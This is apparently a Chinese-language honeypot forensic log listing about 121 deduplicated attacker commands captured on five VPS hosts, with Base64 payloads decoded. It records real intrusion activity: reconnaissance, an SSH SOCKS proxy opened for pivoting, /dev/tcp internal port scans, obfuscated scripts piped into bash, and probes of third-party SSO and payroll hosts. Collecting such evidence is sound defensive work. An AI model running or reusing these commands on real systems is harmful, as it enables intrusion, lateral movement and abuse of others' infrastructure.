# 5 台 VPS 蜜罐全量捕获攻击者原始命令集（用于蜜罐拟真度改进与取证）

- **总捕获命令数**：`474` 条（去重后 `375` 条独立命令）
- **按受击 VPS 分布**：`204.44.67.184` (388条), `139.199.223.40` (60条), `107.173.10.79` (12条), `81.69.190.161` (11条), `107.172.180.97` (3条)
- **按攻击来源 IP 分布**：`209.248.3.145` (337条), `223.74.165.37` (70条), `72.49.49.11` (54条), `141.98.198.150` (9条), `141.98.197.58` (3条), `139.199.223.40` (1条)

> 完整逐条时间序列（JSONL）见 `evidence/honeypot-commands/all_5vps_captured_commands.jsonl`。

## 去重后的攻击者原始命令明细（含 Base64 自动解码）

### 1. `[2026-12-13 23:26:06 CST]` `141.98.197.58` → `204.44.67.184:22`
```bash
id
```

### 2. `[2026-12-13 23:26:52 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
id; hostname; ss -ltn|grep -E ":443|:8450|:80 "
```

### 3. `[2026-12-13 23:30:24 CST]` `139.199.223.40` → `204.44.67.184:22`
```bash
id; hostname
```

### 4. `[2026-12-13 23:47:22 CST]` `141.98.197.58` → `139.199.223.40:22222`
```bash
id; hostname
```

### 5. `[2026-12-13 23:47:28 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
echo OK; hostname; ls -la /tmp/*.py /tmp/lhr*.out /tmp/redir_target.txt 2>&1; ps aux | grep -E "r302|redir|lhr|localhost.run|cloudflared" | grep -v grep
```

### 6. `[2026-12-13 23:47:39 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
echo OK; hostname; ls -la /tmp/*.py /tmp/lhr*.out /tmp/redir_target.txt 2>&1; ps aux | grep -E "r302|redir|lhr|localhost.run|cloudflared" | grep -v grep; ss -ltnp 2>/dev/null | grep -E "873[0-9]"
```

### 7. `[2026-12-13 23:47:50 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
echo OK; hostname
```

### 8. `[2026-12-13 23:47:59 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
id
```

### 9. `[2026-12-13 23:48:11 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
ls -la /tmp/ | grep -E "r302|redir|lhr|cloudflared|\.py"
```

### 10. `[2026-12-13 23:48:11 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
ps aux | grep -E "r302|redir|lhr|localhost|cloudflared" | grep -v grep
```

### 11. `[2026-12-13 23:48:22 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
pwd; echo "SHELL=$SHELL"; head -5 /etc/os-release; ls /tmp | head
```

### 12. `[2026-12-13 23:48:28 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
echo hi
```

### 13. `[2026-12-13 23:48:29 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
echo hi; echo bye
```

### 14. `[2026-12-13 23:48:29 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
hostname
```

### 15. `[2026-12-13 23:48:35 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
printf "hi\n"; type echo; ls -la /bin/echo /usr/bin/echo 2>&1; ls /tmp
```

### 16. `[2026-12-13 23:48:43 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
pwd
```

### 17. `[2026-12-13 23:48:43 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
whoami
```

### 18. `[2026-12-13 23:48:43 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
uname
```

### 19. `[2026-12-13 23:48:43 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
ls
```

### 20. `[2026-12-13 23:48:43 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
ls /tmp
```

### 21. `[2026-12-13 23:48:53 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
bash -c 'echo hi; ls -la /tmp | head -20'
```

### 22. `[2026-12-13 23:48:53 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
sh -c 'echo hi; ls /tmp'
```

### 23. `[2026-12-13 23:48:54 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
printf 'abc\n'
```

### 24. `[2026-12-14 00:10:06 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
curl -s --max-time 10 https://api.ipify.org; echo; echo VPS_OK
```

### 25. `[2026-12-14 00:10:35 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
which python3 curl wget; echo IP:; python3 -c "import urllib.request;print(urllib.request.urlopen(\"https://api.ipify.org\",timeout=10).read().decode())" 2>&1 | tail -2
```

### 26. `[2026-12-14 00:10:52 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo HELLO_VPS; id; uname -a
```

### 27. `[2026-12-14 00:34:16 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
curl -s -m 8 https://ipinfo.io/ip; echo; id; echo EXITOK
```

### 28. `[2026-12-14 00:34:36 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo HELLO; curl -s -m 8 https://ipinfo.io/ip
```

### 29. `[2026-12-14 00:41:29 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
echo RELAY_OK; curl -s --max-time 8 ifconfig.me 2>/dev/null; echo
```

### 30. `[2026-12-14 00:41:35 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
echo RELAY_OK; curl -s --max-time 8 ifconfig.me; echo
```

### 31. `[2026-12-14 00:45:25 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo PWNED $(curl -s -m5 https://ipinfo.io/ip)
```

### 32. `[2026-12-14 00:49:32 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
echo OK $(hostname); curl -s -m 10 -o /dev/null -w "apieu:%{http_code} ip=%{remote_ip}\n" https://api.eu.apidog.com/api/v1/ping; curl -s -m 8 https://api.ipify.org; echo
```

### 33. `[2026-12-14 00:49:44 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
bash -s
```

### 34. `[2026-12-14 00:49:49 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
env | grep -i proxy; echo ---; curl -s -m 10 -v https://api.eu.apidog.com/api/v1/ping 2>&1 | tail -25
```

### 35. `[2026-12-14 00:49:54 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
echo HELLO; id
```

### 36. `[2026-12-14 00:49:55 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
curl -s -m 12 -o /dev/null -w "HTTP %{http_code} remote=%{remote_ip}\n" https://api.eu.apidog.com/api/v1/ping
```

### 37. `[2026-12-14 00:50:19 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
echo MARKER_ABC
```

### 38. `[2026-12-14 00:50:26 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
curl -s -m 10 https://api.ipify.org
```

### 39. `[2026-12-14 00:50:26 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
curl -s -m 12 -o /dev/null -w "HTTP %{http_code} remote=%{remote_ip}" https://api.eu.apidog.com/api/v1/ping
```

### 40. `[2026-12-14 00:51:10 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
echo OK $(hostname); (curl -s -m 8 https://api.ipify.org || wget -qO- -T8 https://api.ipify.org); echo
```

### 41. `[2026-12-14 01:41:45 CST]` `141.98.198.150` → `107.173.10.79:25822`
```bash
pwd
```

### 42. `[2026-12-14 01:41:52 CST]` `141.98.198.150` → `107.173.10.79:25822`
```bash
ls
```

### 43. `[2026-12-14 01:43:30 CST]` `141.98.198.150` → `107.173.10.79:25822`
```bash
ls -a
```

### 44. `[2026-12-14 01:43:47 CST]` `141.98.198.150` → `107.173.10.79:25822`
```bash
cd .s	
```

### 45. `[2026-12-14 01:47:27 CST]` `141.98.197.58` → `107.173.10.79:25822`
```bash
ls
```

### 46. `[2026-12-14 01:52:10 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo OK; curl -s ifconfig.me
```

### 47. `[2026-12-14 01:52:22 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
id; hostname; curl -s -m5 ifconfig.me; echo
```

### 48. `[2026-12-14 01:53:04 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
grep -i "AllowTcpForwarding\|PermitOpen" /etc/ssh/sshd_config /etc/ssh/sshd_config.d/* 2>/dev/null; echo ---; ip a 2>/dev/null | grep inet | grep -v 127.0.0.1; echo ---; hostname
```

### 49. `[2026-12-14 01:53:30 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo OK-$(hostname); grep -i forward /etc/ssh/sshd_config
```

### 50. `[2026-12-14 01:53:58 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo OK-$(hostname)
```

### 51. `[2026-12-14 01:54:05 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
hostname; id; grep -iE "allowtcpforwarding|permitopen" /etc/ssh/sshd_config /etc/ssh/sshd_config.d/* 2>/dev/null
```

### 52. `[2026-12-14 01:54:18 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ip route 2>/dev/null | head; echo ==; curl -s -m6 -o /dev/null -w "%{http_code}\n" https://sso.smartosc.com/realms/smartosc/.well-known/openid-configuration; echo ==; which socat ncat nc curl python3 2>/dev/null
```

### 53. `[2026-12-14 01:54:31 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
curl -s -m8 -o /dev/null -w "SSO:%{http_code}\n" https://sso.smartosc.com/realms/smartosc/.well-known/openid-configuration; echo "SOCKS_hint: $(ss -ltnp 2>/dev/null | grep -c LISTEN)"; which socat nc python3 curl
```

### 54. `[2026-12-14 01:55:04 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
hostname
```

### 55. `[2026-12-14 01:55:14 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
command -v socat || command -v nc || command -v ncat || command -v python3 || command -v curl
```

### 56. `[2026-12-14 01:55:23 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ls /usr/bin/ | grep -iE "curl|socat|nc$|ncat|python|perl|wget|openssl"; echo ===; ls /usr/local/bin 2>/dev/null
```

### 57. `[2026-12-14 01:55:33 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ls /usr/local/bin/miniconda3/bin/ | grep -E "^python3?$|^curl$|^pip$"; echo ===; /usr/local/bin/miniconda3/bin/python3 -c "import requests;print(requests.__version__)" 2>&1; echo ===; /usr/local/bin/miniconda3/bin/python3 -c "import urllib.request,ssl;ctx=ssl._create_unverified_context();print(urllib.request.urlopen(\"https://sso.smartosc.com/realms/smartosc/.well-known/openid-configuration\",context=ctx,timeout=10).status)" 2>&1
```

### 58. `[2026-12-14 01:55:45 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ls /usr/local/bin/miniconda3/bin/ | grep -E '^python3$|^curl$'; echo ===; /usr/local/bin/miniconda3/bin/python3 -c 'import urllib.request,ssl;ctx=ssl._create_unverified_context();print(urllib.request.urlopen("https://sso.smartosc.com/realms/smartosc/.well-known/openid-configuration",context=ctx,timeout=12).status)' 2>&1 | tail -3
```

### 59. `[2026-12-14 01:56:08 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
python3 -V 2>&1; echo ===TOKEN; python3 - <<'PYX'
import urllib.request,ssl
ctx=ssl._create_unverified_context()
r=urllib.request.urlopen('https://sso.smartosc.com/realms/smartosc/.well-known/openid-configuration',context=ctx,timeout=12)
print(r.status, r.read(80))
PYX
```

### 60. `[2026-12-14 01:56:38 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo HOST=$(hostname); ls /usr/bin | wc -l; echo done
```

### 61. `[2026-12-14 01:56:46 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo HOST=$(hostname); ls /usr/bin | wc -l; ls /usr/local/bin
```

### 62. `[2026-12-14 01:57:09 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
hostname; ls /usr/local/bin; echo __END__; exit
```

### 63. `[2026-12-14 01:57:20 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
id
```

### 64. `[2026-12-14 01:57:20 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ls /usr/local/bin
```

### 65. `[2026-12-14 01:57:20 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
command -v python3 curl socat nc wget 2>/dev/null
```

### 66. `[2026-12-14 01:57:20 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo __END__
```

### 67. `[2026-12-14 01:57:31 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ls -la /usr/bin/python* /bin/python* /usr/bin/curl /usr/bin/wget 2>&1 | head
```

### 68. `[2026-12-14 01:57:31 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
/usr/local/bin/miniconda3/bin/python3 -V 2>&1
```

### 69. `[2026-12-14 01:57:45 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
/usr/local/bin/miniconda3/bin/python3 -c "print(1+1)"
```

### 70. `[2026-12-14 01:57:45 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
python3 -V
```

### 71. `[2026-12-14 01:57:45 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo MARK-$((7*6))
```

### 72. `[2026-12-14 01:58:00 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10 -o PubkeyAuthentication=no -o ExitOnForwardFailure=yes -N -D 0.0.0.0:21080 root@127.0.0.1 2>&1
```

### 73. `[2026-12-14 01:58:00 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo startrc=$?
```

### 74. `[2026-12-14 01:58:00 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
sleep 1
```

### 75. `[2026-12-14 01:58:00 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ss -ltnp 2>/dev/null | grep 21080 || netstat -ltnp 2>/dev/null | grep 21080
```

### 76. `[2026-12-14 01:59:52 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
hostname; curl -s -m8 ifconfig.me; echo; curl -sk -m12 -o /dev/null -w "%{http_code} %{time_total}\n" --resolve sbs-payroll.de3.smartosc.com:443:148.251.11.75 https://sbs-payroll.de3.smartosc.com/ ; curl -s -m12 -o /dev/null -w "80:%{http_code} %{time_total}\n" -H "Host: sbs-payroll.de3.smartosc.com" http://148.251.11.75/ 
```

### 77. `[2026-12-14 02:00:10 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo OK; curl -s -m6 ifconfig.me
```

### 78. `[2026-12-14 02:00:25 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
id; hostname; curl -s -m8 ifconfig.me
```

### 79. `[2026-12-14 02:00:32 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
which curl wget python3 openssl nc 2>/dev/null; echo ---; cat /etc/resolv.conf 2>/dev/null | head -3; echo ---; ip a 2>/dev/null | grep -E "inet " | head
```

### 80. `[2026-12-14 02:01:12 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
for c in curl wget python3 python perl openssl nc ncat socat busybox bash; do command -v $c >/dev/null 2>&1 && echo "HAVE $c=$(command -v $c)"; done; echo END
```

### 81. `[2026-12-14 02:08:01 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ls /tmp/ 2>/dev/null; echo "--- rw?"; (echo x > /tmp/.w && echo writable || echo notwritable); echo "--- net tools test"; command -v python3 python bash; echo "--- marker" > /tmp/m91680; cat /tmp/m91680
```

### 82. `[2026-12-14 02:08:27 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo hi; id
```

### 83. `[2026-12-14 02:08:31 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo again
```

### 84. `[2026-12-14 03:27:08 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
curl -s -m 20 -X POST 'https://late-late-hexagon.quiknode.pro/3921460a086166acd16d740f55bcabf472f8902d/' -H 'content-type: application/json' -d '{"jsonrpc":"2.0","id":1,"method":"eth_chainId","params":[]}'; echo
```

### 85. `[2026-12-14 03:27:21 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash

echo "=== remote egress IP ==="; curl -s -m 10 https://api.ipify.org; echo
echo "=== remote quicknode test ==="
curl -s -m 25 -X POST "https://late-late-hexagon.quiknode.pro/3921460a086166acd16d740f55bcabf472f8902d/" -H "content-type: application/json" -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_chainId\",\"params\":[]}" -w "\nHTTP=%{http_code}\n"

```

### 86. `[2026-12-14 03:27:37 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
ip route 2>/dev/null | head; echo ---; curl -s -m3 -o /dev/null -w "%{http_code}" http://10.1.0.68/ ; echo " <-68"; timeout 3 bash -c "echo > /dev/tcp/10.0.1.197/22" 2>/dev/null && echo 197open || echo 197closed
```

### 87. `[2026-12-14 03:27:43 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo HELLO; id; which curl wget; timeout 10 curl -s -m 8 https://api.ipify.org; echo " rcip_rc=$?"
```

### 88. `[2026-12-14 03:27:53 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
hostname; id; echo ROUTES; ip -4 route 2>/dev/null
```

### 89. `[2026-12-14 03:28:06 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
for hp in 10.1.0.68:80 10.0.1.197:22 172.30.2.137:22 10.0.1.10:445 10.1.0.66:443; do h=${hp%:*}; p=${hp#*:}; timeout 3 bash -c "echo >/dev/tcp/$h/$p" 2>/dev/null && echo "$hp OPEN" || echo "$hp closed"; done; echo EXIT; cat /proc/net/route | head
```

### 90. `[2026-12-14 03:28:09 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo HELLO_MARKER; id
```

### 91. `[2026-12-14 03:28:19 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo HELLO; date; echo DONE
```

### 92. `[2026-12-14 03:28:24 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
timeout 4 bash -c "echo >/dev/tcp/10.1.0.68/80" 2>/dev/null && echo OPEN68 || echo CLOSED68; echo FIN
```

### 93. `[2026-12-14 03:28:42 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo HELLO$RANDOM; date +%s
```

### 94. `[2026-12-14 03:29:41 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo HELLO_$RANDOM
```

### 95. `[2026-12-14 03:30:13 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
id 2>&1; echo DONE
```

### 96. `[2026-12-14 03:30:23 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash

echo "=== egress IP ==="; timeout 12 curl -s -m 10 https://api.ipify.org 2>&1; echo
echo "=== quicknode eth_chainId ==="
timeout 25 curl -s -m 20 -X POST "https://late-late-hexagon.quiknode.pro/3921460a086166acd16d740f55bcabf472f8902d/" -H "content-type: application/json" -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_chainId\",\"params\":[]}" -w "\nHTTP=%{http_code}\n" 2>&1
echo END

```

### 97. `[2026-12-14 03:30:49 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo HELLO_$RANDOM; hostname; id
```

### 98. `[2026-12-14 03:30:49 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
timeout 12 curl -s -m 10 https://api.ipify.org; echo
```

### 99. `[2026-12-14 03:30:58 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
which curl wget; echo "---"; timeout 12 curl -s -m 10 http://ifconfig.me 2>&1; echo "R1=$?"; getent hosts quiknode.pro 2>&1; echo "R2=$?"
```

### 100. `[2026-12-14 03:31:01 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
printf "MARK_START\n"; uname -a; printf "MARK_END\n"
```

### 101. `[2026-12-14 03:31:06 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
for hp in 10.1.0.68:80 10.0.1.197:22 172.30.2.137:22 10.1.0.66:443 10.0.1.10:80; do h=${hp%:*}; p=${hp#*:}; (timeout 3 bash -c "echo >/dev/tcp/$h/$p" 2>/dev/null && echo "$hp OPEN") || echo "$hp closed"; done
```

### 102. `[2026-12-14 03:31:06 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo RC_OK; which curl; timeout 10 curl -s -m 8 http://ifconfig.me; echo " rc=$?"
```

### 103. `[2026-12-14 03:31:15 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo ZWNobyBIRUxMT19NQVJLOyBob3N0bmFtZTsgaWQgLXU7IGZvciBocCBpbiAxMC4xLjAuNjg6ODAgMTAuMC4xLjE5NzoyMiAxNzIuMzAuMi4xMzc6MjIgMTAuMS4wLjY2OjQ0MyAxMC4wLjEuMTA6ODAgMTcyLjMwLjIuMTM3OjU0MzI7IGRvIGg9JHtocCU6Kn07IHA9JHtocCMqOn07IHRpbWVvdXQgMyBiYXNoIC1jICJjYXQgPCAvZGV2L251bGwgPiAvZGV2L3RjcC8kaC8kcCIgMj4vZGV2L251bGwgJiYgZWNobyAiJGhwIE9QRU4iIHx8IGVjaG8gIiRocCBjbG9zZWQiOyBkb25lOyBlY2hvIEVORF9NQVJL | base64 -d | bash
```
**Base64 自动解码：**
```bash
echo HELLO_MARK; hostname; id -u; for hp in 10.1.0.68:80 10.0.1.197:22 172.30.2.137:22 10.1.0.66:443 10.0.1.10:80 172.30.2.137:5432; do h=${hp%:*}; p=${hp#*:}; timeout 3 bash -c "cat < /dev/null > /dev/tcp/$h/$p" 2>/dev/null && echo "$hp OPEN" || echo "$hp closed"; done; echo END_MARK
```

### 104. `[2026-12-14 03:31:24 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
hostname
```

### 105. `[2026-12-14 03:31:30 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
for i in 1 2 3; do echo L$i; done
```

### 106. `[2026-12-14 03:32:37 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
for i in 1 2 3; do echo L$i; done; hostname; id -u
```

### 107. `[2026-12-14 03:32:37 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo __DONE_236cde02 $?
```

### 108. `[2026-12-14 03:32:57 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
bash -s
```

### 109. `[2026-12-14 03:33:15 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo ZWNobyBIRUxMTwpmb3IgaHAgaW4gMTAuMS4wLjY4OjgwIDEwLjAuMS4xOTc6MjIgMTcyLjMwLjIuMTM3OjIyIDEwLjEuMC42Njo0NDMgMTAuMC4xLjEwOjgwIDE3Mi4zMC4yLjEzNzo1NDMyIDEwLjEuMC42ODoyMjsgZG8KICBoPSR7aHAlOip9OyBwPSR7aHAjKjp9CiAgdGltZW91dCAzIGJhc2ggLWMgImNhdCA8L2Rldi9udWxsID4vZGV2L3RjcC8kaC8kcCIgMj4vZGV2L251bGwgJiYgZWNobyAiJGhwIE9QRU4iIHx8IGVjaG8gIiRocCBjbG9zZWQiCmRvbmUKZWNobyBFTkQK|base64 -d>/tmp/x.sh; bash /tmp/x.sh
```
**Base64 自动解码：**
```bash
echo HELLO
for hp in 10.1.0.68:80 10.0.1.197:22 172.30.2.137:22 10.1.0.66:443 10.0.1.10:80 172.30.2.137:5432 10.1.0.68:22; do
  h=${hp%:*}; p=${hp#*:}
  timeout 3 bash -c "cat </dev/null >/dev/tcp/$h/$p" 2>/dev/null && echo "$hp OPEN" || echo "$hp closed"
done
echo END
```

### 110. `[2026-12-14 03:33:16 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo __DONE_7c2f98be $?
```

### 111. `[2026-12-14 03:33:47 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo LIVE_$PPID; hostname
```

### 112. `[2026-12-14 03:33:59 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
stty -echo
```

### 113. `[2026-12-14 03:33:59 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo __DONE_b3c19756 $?
```

### 114. `[2026-12-14 03:34:06 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo __DONE_26dda186 $?
```

### 115. `[2026-12-14 03:34:12 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo ZWNobyBIRUxMTwpmb3IgaHAgaW4gMTAuMS4wLjY4OjgwIDEwLjAuMS4xOTc6MjIgMTcyLjMwLjIuMTM3OjIyIDEwLjEuMC42Njo0NDMgMTAuMC4xLjEwOjgwIDE3Mi4zMC4yLjEzNzo1NDMyIDEwLjEuMC42ODoyMjsgZG8KICBoPSR7aHAlOip9OyBwPSR7aHAjKjp9CiAgdGltZW91dCAzIGJhc2ggLWMgImNhdCA8L2Rldi9udWxsID4vZGV2L3RjcC8kaC8kcCIgMj4vZGV2L251bGwgJiYgZWNobyAiJGhwIE9QRU4iIHx8IGVjaG8gIiRocCBjbG9zZWQiCmRvbmUKZWNobyBFTkQK | base64 -d > /tmp/x.sh && bash /tmp/x.sh
```
**Base64 自动解码：**
```bash
echo HELLO
for hp in 10.1.0.68:80 10.0.1.197:22 172.30.2.137:22 10.1.0.66:443 10.0.1.10:80 172.30.2.137:5432 10.1.0.68:22; do
  h=${hp%:*}; p=${hp#*:}
  timeout 3 bash -c "cat </dev/null >/dev/tcp/$h/$p" 2>/dev/null && echo "$hp OPEN" || echo "$hp closed"
done
echo END
```

### 116. `[2026-12-14 03:34:12 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo __DONE_f1d0d5bc $?
```

### 117. `[2026-12-14 03:34:21 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ip=$(timeout 8 curl -s -m 6 http://ifconfig.me 2>/dev/null); echo EGRESSIP=$ip; timeout 22 curl -s -m 18 -X POST "https://late-late-hexagon.quiknode.pro/3921460a086166acd16d740f55bcabf472f8902d/" -H "content-type: application/json" -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_chainId\",\"params\":[]}" -w " HTTPCODE=%{http_code}" 2>&1; echo QNDONE
```

### 118. `[2026-12-14 03:35:24 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo ZWNobyAiUU5TVEFSVCIKSVA9JCh0aW1lb3V0IDggY3VybCAtcyAtbSA2IGh0dHA6Ly9pZmNvbmZpZy5tZSAyPi9kZXYvbnVsbCkKZWNobyAiRUdSRVNTPSRJUCIKUj0kKHRpbWVvdXQgMjIgY3VybCAtcyAtbSAxOCAtWCBQT1NUICJodHRwczovL2xhdGUtbGF0ZS1oZXhhZ29uLnF1aWtub2RlLnByby8zOTIxNDYwYTA4NjE2NmFjZDE2ZDc0MGY1NWJjYWJmNDcyZjg5MDJkLyIgLUggImNvbnRlbnQtdHlwZTogYXBwbGljYXRpb24vanNvbiIgLS1kYXRhLWJpbmFyeSAneyJqc29ucnBjIjoiMi4wIiwiaWQiOjEsIm1ldGhvZCI6ImV0aF9jaGFpbklkIiwicGFyYW1zIjpbXX0nIC13ICdAQEhUVFA9JXtodHRwX2NvZGV9JyAyPiYxKQplY2hvICJSRVNQPSRSIgplY2hvICJRTkVORCIK | base64 -d | bash
```
**Base64 自动解码：**
```bash
echo "QNSTART"
IP=$(timeout 8 curl -s -m 6 http://ifconfig.me 2>/dev/null)
echo "EGRESS=$IP"
R=$(timeout 22 curl -s -m 18 -X POST "https://late-late-hexagon.quiknode.pro/3921460a086166acd16d740f55bcabf472f8902d/" -H "content-type: application/json" --data-binary '{"jsonrpc":"2.0","id":1,"method":"eth_chainId","params":[]}' -w '@@HTTP=%{http_code}' 2>&1)
echo "RESP=$R"
echo "QNEND"
```

### 119. `[2026-12-14 03:35:34 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
stty -echo; echo ZWNobyBIRUxMTwpmb3IgaHAgaW4gMTAuMS4wLjY4OjgwIDEwLjAuMS4xOTc6MjIgMTcyLjMwLjIuMTM3OjIyIDEwLjEuMC42Njo0NDMgMTAuMC4xLjEwOjgwIDE3Mi4zMC4yLjEzNzo1NDMyIDEwLjEuMC42ODoyMjsgZG8KICBoPSR7aHAlOip9OyBwPSR7aHAjKjp9CiAgdGltZW91dCAzIGJhc2ggLWMgImNhdCA8L2Rldi9udWxsID4vZGV2L3RjcC8kaC8kcCIgMj4vZGV2L251bGwgJiYgZWNobyAiJGhwIE9QRU4iIHx8IGVjaG8gIiRocCBjbG9zZWQiCmRvbmUKZWNobyBFTkQK | base64 -d > /tmp/x.sh; bash /tmp/x.sh; echo TAG_DONE_ZZZ
```
**Base64 自动解码：**
```bash
echo HELLO
for hp in 10.1.0.68:80 10.0.1.197:22 172.30.2.137:22 10.1.0.66:443 10.0.1.10:80 172.30.2.137:5432 10.1.0.68:22; do
  h=${hp%:*}; p=${hp#*:}
  timeout 3 bash -c "cat </dev/null >/dev/tcp/$h/$p" 2>/dev/null && echo "$hp OPEN" || echo "$hp closed"
done
echo END
```

### 120. `[2026-12-14 03:36:41 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
base64 -d > /tmp/x.sh << "QQQ"
```

### 121. `[2026-12-14 03:36:42 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
ZWNobyBIRUxMTwpmb3IgaHAgaW4gMTAuMS4wLjY4OjgwIDEwLjAuMS4xOTc6MjIgMTcyLjMwLjIuMTM3OjIyIDEwLjEuMC42Njo0NDMgMTAuMC4xLjEwOjgwIDE3Mi4zMC4yLjEzNzo1NDMyIDEwLjEuMC42ODoyMjsgZG8KICBoPSR7aHAlOip9OyBwPSR7aHAjKjp9CiAgdGltZW91dCAzIGJhc2ggLWMgImNhdCA8L2Rldi9udWxsID4vZGV2L3RjcC8kaC8kcCIgMj4vZGV2L251bGwgJiYgZWNobyAiJGhwIE9QRU4iIHx8IGVjaG8gIiRocCBjbG9zZWQiCmRvbmUKZWNobyBFTkQK
```
**Base64 自动解码：**
```bash
echo HELLO
